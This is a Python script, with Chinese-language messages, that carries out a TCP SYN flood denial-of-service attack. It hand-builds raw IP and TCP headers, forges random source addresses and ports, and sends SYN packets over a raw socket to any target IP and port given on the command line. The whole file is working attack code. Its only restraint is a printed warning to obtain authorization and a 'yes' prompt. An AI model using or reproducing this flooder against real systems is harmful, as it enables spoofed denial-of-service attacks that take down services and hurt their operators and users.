import socket
import random
import struct
import sys

def checksum(data):
    if len(data) % 2:
        data += b'\x00'
    s = 0
    for i in range(0, len(data), 2):
        w = (data[i] << 8) + data[i + 1]
        s = s + w
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    s = ~s & 0xFFFF
    return s


def create_ip_header(source_ip, dest_ip):
    ip_ihl = 5
    ip_ver = 4
    ip_tos = 0
    ip_tot_len = 20 + 20
    ip_id = random.randint(0, 65535)
    ip_frag_off = 0
    ip_ttl = 255
    ip_proto = socket.IPPROTO_TCP
    ip_check = 0

    ip_saddr = socket.inet_aton(source_ip)
    ip_daddr = socket.inet_aton(dest_ip)

    ip_ihl_ver = (ip_ver << 4) + ip_ihl

    ip_header = struct.pack('!BBHHHBBH4s4s',
                            ip_ihl_ver, ip_tos, ip_tot_len,
                            ip_id, ip_frag_off, ip_ttl,
                            ip_proto, ip_check,
                            ip_saddr, ip_daddr)

    ip_check = checksum(ip_header)

    ip_header = struct.pack('!BBHHHBBH4s4s',
                            ip_ihl_ver, ip_tos, ip_tot_len,
                            ip_id, ip_frag_off, ip_ttl,
                            ip_proto, ip_check,
                            ip_saddr, ip_daddr)

    return ip_header


def create_tcp_header(source_ip, dest_ip, source_port, dest_port):
    tcp_seq = random.randint(0, 4294967295)
    tcp_ack_seq = 0
    tcp_doff = 5
    tcp_flags = 0b000010  # SYN
    tcp_window = socket.htons(5840)
    tcp_check = 0
    tcp_urg_ptr = 0

    offset_res = (tcp_doff << 4) + 0

    tcp_header = struct.pack('!HHLLBBHHH',
                             source_port, dest_port,
                             tcp_seq, tcp_ack_seq,
                             offset_res, tcp_flags,
                             tcp_window, tcp_check,
                             tcp_urg_ptr)

    source_address = socket.inet_aton(source_ip)
    dest_address = socket.inet_aton(dest_ip)
    placeholder = 0
    protocol = socket.IPPROTO_TCP
    tcp_length = len(tcp_header)

    pseudo_header = struct.pack('!4s4sBBH',
                                source_address, dest_address,
                                placeholder, protocol, tcp_length)

    psh = pseudo_header + tcp_header

    tcp_check = checksum(psh)

    tcp_header = struct.pack('!HHLLBBH',
                             source_port, dest_port,
                             tcp_seq, tcp_ack_seq,
                             offset_res, tcp_flags,
                             tcp_window) + struct.pack('H', tcp_check) + struct.pack('!H', tcp_urg_ptr)

    return tcp_header


def syn_flood(target_ip, target_port, num_packets):
    print(f"正在向 {target_ip}:{target_port} 发送 {num_packets} 个 SYN 数据包...")

    sent_packets = 0

    try:
        with socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW) as s:
            for _ in range(num_packets):
                source_ip = f"{random.randint(1, 254)}.{random.randint(1, 254)}.{random.randint(1, 254)}.{random.randint(1, 254)}"
                source_port = random.randint(1024, 65535)

                ip_header = create_ip_header(source_ip, target_ip)
                tcp_header = create_tcp_header(source_ip, target_ip, source_port, target_port)

                packet = ip_header + tcp_header

                s.sendto(packet, (target_ip, 0))

                sent_packets += 1
                sys.stdout.write(f"\r已发送数据包: {sent_packets}/{num_packets}")
                sys.stdout.flush()

    except PermissionError:
        print("\n[!] 错误: 需要管理员/root权限来创建原始套接字。")
        print("请在Linux/macOS上使用 'sudo python script.py' 运行。")
    except Exception as e:
        print(f"\n[!] 发生错误: {e}")

    print(f"\n完成。总计发送 {sent_packets} 个数据包。")


if __name__ == "__main__":
    print("=" * 60)
    print("TCP SYN Flood ")
    print("=" * 60)

    if len(sys.argv) < 3:
        print("用法: sudo python syn_flood.py <目标IP> <目标端口> [数据包数量]")
        print("示例: sudo python syn_flood.py 192.168.1.100 80 1000")
        input("按回车退出...")
        sys.exit()

    TARGET_IP = sys.argv[1]
    TARGET_PORT = int(sys.argv[2])
    NUM_PACKETS = int(sys.argv[3]) if len(sys.argv) > 3 else 100

    print("警告: 此操作具有攻击性，请确保您已获得完全授权！")
    confirm = input("输入 'yes' 继续: ")
    if confirm.lower() == 'yes':
        syn_flood(TARGET_IP, TARGET_PORT, NUM_PACKETS)
    else:
        print("操作已取消。")

    input("按回车退出...")
